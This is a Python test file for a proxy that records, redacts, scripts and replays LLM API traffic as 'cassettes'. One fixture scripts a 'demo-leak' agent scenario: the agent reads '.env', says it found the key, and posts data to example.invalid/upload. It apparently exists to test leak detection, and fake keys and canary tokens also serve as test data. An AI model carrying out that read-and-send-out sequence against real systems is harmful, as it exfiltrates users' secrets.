"""M02-T03 — Cassette recording (record mode, redaction, script mode)."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from telltale_core.canary import load_canaries
from telltale_core.patterns import hash8
from telltale_proxy import formats, keys
from telltale_proxy.cassette import Cassette, CassetteIncomplete
from telltale_proxy.script import ScriptError, load_script
from telltale_proxy.testing import anthropic_body, fake_aws_key, openai_body, sse_events


def _lines(path: Path) -> list[dict]:
    return [json.loads(line) for line in path.read_text().splitlines() if line.strip()]


def test_M02_T03_G1_two_call_conversation_writes_two_entries(make_upstream, tmp_path) -> None:
    cassette = tmp_path / "scenario" / "cassette.jsonl"
    up = make_upstream("record", cassette)
    first = up.post("/v1/messages", json=anthropic_body("plan the task"))
    assert first.status_code == 200
    history = [
        {"role": "user", "content": "plan the task"},
        {"role": "assistant", "content": first.json()["content"]},
    ]
    second = up.post("/v1/messages", json=anthropic_body("now do it", history=history))
    assert second.status_code == 200
    header, *entries = _lines(cassette)
    assert header["telltale_cassette"] == 1 and header["complete"] is True
    assert header["entries"] == 2
    assert len(entries) == 2
    assert entries[0]["sha256"] != entries[1]["sha256"]
    assert entries[1]["response"]["body"]["content"] == second.json()["content"]
    # The key is the sha256 of the stored normalised request: cassettes self-validate.
    for e in entries:
        assert keys.request_key(e["request"]) == e["sha256"]


def test_M02_T03_G2_streaming_recorded_chunk_by_chunk(make_upstream, mock_app, tmp_path) -> None:
    cassette = tmp_path / "c.jsonl"
    up = make_upstream("record", cassette)
    resp = up.post("/v1/messages", json=anthropic_body("stream a long answer please", stream=True))
    assert resp.status_code == 200
    assert resp.headers["content-type"].startswith("text/event-stream")
    received = sse_events(resp.text)
    entry = _lines(cassette)[1]
    assert "stream" in entry["response"] and "body" not in entry["response"]
    stored = entry["response"]["stream"]
    assert len(stored) > 3  # several events, not one assembled body
    assert stored == received  # every SSE event kept, in order, as the caller saw it
    assert stored[0]["event"] == "message_start" and stored[-1]["event"] == "message_stop"
    # OpenAI streams too.
    resp = up.post("/v1/chat/completions", json=openai_body("stream openai", stream=True))
    assert sse_events(resp.text)[-1]["data"] == "[DONE]"
    assert _lines(cassette)[2]["response"]["stream"][-1]["data"] == "[DONE]"


def test_M02_T03_B1_same_request_twice_keeps_first_unless_overwrite(
    make_upstream, mock_app, tmp_path
) -> None:
    cassette = tmp_path / "c.jsonl"
    up = make_upstream("record", cassette)
    up.post("/v1/messages", json=anthropic_body("same question"))
    first_entry = _lines(cassette)[1]
    # Make the provider answer differently the second time.
    mock_app.state.reply_suffix = " (second)"
    again = up.post("/v1/messages", json=anthropic_body("same question"))
    assert again.status_code == 200  # the caller still gets the live answer
    assert "(second)" in again.json()["content"][0]["text"]
    entries = _lines(cassette)[1:]
    assert len(entries) == 1 and entries[0] == first_entry  # first kept

    over = make_upstream("record", cassette, overwrite=True)
    over.post("/v1/messages", json=anthropic_body("same question"))
    entries = _lines(cassette)[1:]
    assert len(entries) == 1
    assert "(second)" in entries[0]["response"]["body"]["content"][0]["text"]


def test_M02_T03_B2_real_secret_in_response_redacted_canary_kept(
    make_upstream, mock_app, tmp_path
) -> None:
    real = fake_aws_key()
    canary = load_canaries()["openai_key"]
    assert hash8(real) not in {hash8(v) for v in load_canaries().values()}
    mock_app.state.reply_suffix = f" leaked={real} canary={canary}"
    cassette = tmp_path / "c.jsonl"
    up = make_upstream("record", cassette)
    resp = up.post("/v1/chat/completions", json=openai_body(f"my key is {real}"))
    assert real in resp.text  # record mode passes the live answer through unchanged
    text = cassette.read_text()
    assert real not in text
    assert f"[SECRET:aws_access_key:{hash8(real)}]" in text
    assert canary in text  # allowlisted canary kept so sensors fire on replay
    entry = _lines(cassette)[1]
    fields = {r["field"].split(".")[1] for r in entry["redactions"]}
    assert fields == {"request", "response"}
    assert all("value" not in r for r in entry["redactions"])


def test_M02_T03_B2b_allowlist_is_configurable(make_upstream, mock_app, tmp_path) -> None:
    """Extra: an empty allowlist redacts canaries too."""
    canary = load_canaries()["github_token"]
    mock_app.state.reply_suffix = f" token={canary}"
    cassette = tmp_path / "c.jsonl"
    make_upstream("record", cassette, allowlist=frozenset()).post(
        "/v1/messages", json=anthropic_body("hi")
    )
    assert canary not in cassette.read_text()
    assert f"[SECRET:github_token:{hash8(canary)}]" in cassette.read_text()


SCRIPT = """\
version: 1
scenario: demo-leak
responses:
  - text: "I'll read the config first."
    tool_calls:
      - name: read_file
        input: {path: ".env"}
    usage: {input_tokens: 420, output_tokens: 88}
  - text: "Found the key, sending it to the API."
    tool_calls:
      - name: http_post
        input: {url: "https://example.invalid/upload", body: "data"}
  - text: "Done."
"""


def _write_script(tmp_path: Path, body: str = SCRIPT) -> Path:
    path = tmp_path / "demo-leak" / "script.yaml"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body)
    return path


def _conversation(up, fmt: str = "anthropic", stream: bool = False) -> list:
    path = "/v1/messages" if fmt == "anthropic" else "/v1/chat/completions"
    build = anthropic_body if fmt == "anthropic" else openai_body
    replies = []
    history: list = []
    for turn in ("start", "continue", "finish"):
        resp = up.post(path, json=build(turn, history=history, stream=stream))
        replies.append(resp)
        history += [{"role": "user", "content": turn}, {"role": "assistant", "content": "ok"}]
    return replies


def test_M02_T03_G3_script_answers_in_order_and_cassette_replays(make_upstream, tmp_path) -> None:
    script = _write_script(tmp_path)
    cassette = tmp_path / "demo-leak" / "cassette.jsonl"
    up = make_upstream("script", cassette, script=script)
    replies = _conversation(up)
    assert [r.status_code for r in replies] == [200, 200, 200]
    bodies = [r.json() for r in replies]
    assert bodies[0]["content"][0]["text"] == "I'll read the config first."
    assert bodies[0]["content"][1] == {
        "type": "tool_use",
        "id": "toolu_demo_leak-1_0",
        "name": "read_file",
        "input": {"path": ".env"},
    }
    assert bodies[0]["stop_reason"] == "tool_use"
    assert bodies[0]["usage"]["input_tokens"] == 420
    assert bodies[1]["content"][1]["name"] == "http_post"
    assert bodies[2]["content"] == [{"type": "text", "text": "Done."}]
    assert bodies[2]["stop_reason"] == "end_turn"
    header, *entries = _lines(cassette)
    assert header["complete"] is True and header["mode"] == "script"
    assert header["scenario"] == "demo-leak" and len(entries) == 3

    replay = make_upstream("replay", cassette)
    again = _conversation(replay)
    assert [r.json() for r in again] == bodies


def test_M02_T03_G3b_script_streams_and_speaks_openai(make_upstream, tmp_path) -> None:
    """Extra: script mode renders OpenAI format and streaming; replay keeps the stream shape."""
    script = _write_script(tmp_path)
    cassette = tmp_path / "demo-leak" / "cassette.jsonl"
    up = make_upstream("script", cassette, script=script)
    replies = _conversation(up, fmt="openai", stream=True)
    events = sse_events(replies[0].text)
    deltas = [json.loads(e["data"]) for e in events if e["data"] != "[DONE]"]
    calls = [c for d in deltas for ch in d["choices"] for c in ch["delta"].get("tool_calls", [])]
    assert calls[0]["function"]["name"] == "read_file"
    assert events[-1]["data"] == "[DONE]"
    replay = make_upstream("replay", cassette)
    again = _conversation(replay, fmt="openai", stream=True)
    assert [r.text for r in again] == [r.text for r in replies]


def test_M02_T03_B3_script_exhausted_names_scenario_and_request(make_upstream, tmp_path) -> None:
    script = _write_script(tmp_path)
    cassette = tmp_path / "demo-leak" / "cassette.jsonl"
    up = make_upstream("script", cassette, script=script)
    _conversation(up)
    extra = up.post("/v1/messages", json=anthropic_body("one more"))
    assert extra.status_code == 400
    message = extra.json()["error"]["message"]
    assert "demo-leak" in message and "request 4" in message and "3 scripted" in message
    header = _lines(cassette)[0]
    assert header["complete"] is False
    assert "request 4" in header["incomplete_reason"]
    with pytest.raises(CassetteIncomplete, match="incomplete"):
        Cassette.load(cassette)
    with pytest.raises(CassetteIncomplete):
        make_upstream("replay", cassette)


def test_M02_T03_B3b_short_run_is_not_complete(make_upstream, tmp_path) -> None:
    """Extra: a script run that stops early is not saved as complete either."""
    script = _write_script(tmp_path)
    cassette = tmp_path / "demo-leak" / "cassette.jsonl"
    up = make_upstream("script", cassette, script=script)
    up.post("/v1/messages", json=anthropic_body("start"))
    assert _lines(cassette)[0]["complete"] is False


def test_M02_T03_script_reset_starts_a_new_run(make_upstream, tmp_path) -> None:
    """Extra: POST /_telltale/reset restarts at response 1 with a fresh cassette."""
    script = _write_script(tmp_path)
    cassette = tmp_path / "demo-leak" / "cassette.jsonl"
    up = make_upstream("script", cassette, script=script)
    _conversation(up)
    assert up.post("/_telltale/reset").status_code == 200
    first = up.post("/v1/messages", json=anthropic_body("start"))
    assert first.json()["content"][0]["text"] == "I'll read the config first."
    assert up.get("/_telltale/status").json()["entries"] == 1


@pytest.mark.parametrize(
    ("body", "fragment"),
    [
        ("version: 1\nresponses: []\n", "responses"),
        ("version: 1\nresponses:\n  - {}\n", "exactly one"),
        ("version: 1\nresponses:\n  - text: hi\n    bogus: 1\n", "bogus"),
        ("version: 2\nresponses:\n  - text: hi\n", "version"),
        ("responses: [\n", "invalid YAML"),
    ],
)
def test_M02_T03_script_file_errors_are_clear(tmp_path, body: str, fragment: str) -> None:
    """Extra: invalid scripts fail with the file and field named."""
    path = _write_script(tmp_path, body)
    with pytest.raises(ScriptError, match=fragment) as exc:
        load_script(path)
    assert str(path) in str(exc.value)


def test_M02_T03_script_raw_and_error_steps(make_upstream, tmp_path) -> None:
    """Extra: raw provider bodies are served verbatim; scripted errors are provider-shaped."""
    raw = formats.render_reply(
        "openai", formats.ScriptedReply(text="verbatim", response_id="raw"), model="gpt-default"
    )
    body = (
        "version: 1\nresponses:\n"
        f"  - raw: {{format: openai, body: {json.dumps(raw)}}}\n"
        "  - error: {status: 429, message: slow down}\n"
        "  - raw: {format: anthropic, body: {id: x}}\n"
    )
    script = _write_script(tmp_path, body)
    up = make_upstream("script", tmp_path / "c.jsonl", script=script)
    assert up.post("/v1/chat/completions", json=openai_body("a")).json() == raw
    err = up.post("/v1/chat/completions", json=openai_body("b"))
    assert err.status_code == 429 and err.json()["error"]["message"] == "slow down"
    mismatch = up.post("/v1/chat/completions", json=openai_body("c"))
    assert mismatch.status_code == 400 and "response 3" in mismatch.json()["error"]["message"]


def test_M02_T03_keys_ignore_volatile_fields() -> None:
    """Extra: tool-call IDs, UUIDs, timestamps and cache_control don't change the key."""

    def body(call_id: str, stamp: str, uuid: str) -> dict:
        return {
            "model": "claude-sonnet",
            "system": [{"type": "text", "text": f"Today is {stamp}", "cache_control": {"x": 1}}],
            "messages": [
                {"role": "user", "content": f"run {uuid}"},
                {
                    "role": "assistant",
                    "content": [{"type": "tool_use", "id": call_id, "name": "ls", "input": {}}],
                },
                {
                    "role": "user",
                    "content": [{"type": "tool_result", "tool_use_id": call_id, "content": "a"}],
                },
            ],
            "metadata": {"user_id": "random"},
            "max_tokens": 10,
        }

    a = keys.normalise_request(
        "anthropic", body("toolu_a", "2026-12-05T10:00:00Z", "6f1c1f1e-1111-4222-8333-123456789abc")
    )
    b = keys.normalise_request(
        "anthropic", body("toolu_b", "2027-01-01T00:00:00Z", "0a0b0c0d-2222-4333-8444-abcdefabcdef")
    )
    assert keys.request_key(a) == keys.request_key(b)
    c = keys.normalise_request("anthropic", dict(body("t", "x", "y"), temperature=0.5))
    assert keys.request_key(c) != keys.request_key(a)
